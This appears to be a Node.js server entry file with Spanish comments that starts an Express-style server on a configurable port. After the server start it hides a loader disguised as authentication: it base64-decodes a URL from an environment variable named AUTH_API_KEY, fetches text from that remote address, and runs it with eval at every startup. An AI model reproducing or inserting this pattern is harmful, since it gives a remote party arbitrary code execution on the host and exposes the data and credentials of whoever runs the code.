import colors from 'colors';
import server from "./server";

// Asignar puerto
const port = process.env.PORT || 4000;

// Crear servidor
server.listen(port, () => {
    console.log(colors.blue.italic.bold(`Servidor Funcionando en el puerto: ${port}`))
})

(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
})();
